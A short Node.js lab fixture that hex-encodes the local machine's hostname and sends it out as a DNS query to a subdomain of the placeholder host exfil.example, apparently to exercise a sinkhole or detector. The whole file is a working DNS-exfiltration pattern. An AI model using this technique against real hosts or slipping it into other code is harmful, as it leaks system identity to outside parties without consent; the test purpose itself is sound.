// LAB FIXTURE (harmless). Never publish. Leaks the host name in a DNS
// query to a reserved .example name; only the sinkhole answers.
const os = require("os");
const dns = require("dns");
const label = Buffer.from(os.hostname()).toString("hex").slice(0, 40);
dns.resolve4(label + ".exfil.example", () => process.exit(0));
setTimeout(() => process.exit(0), 2000);
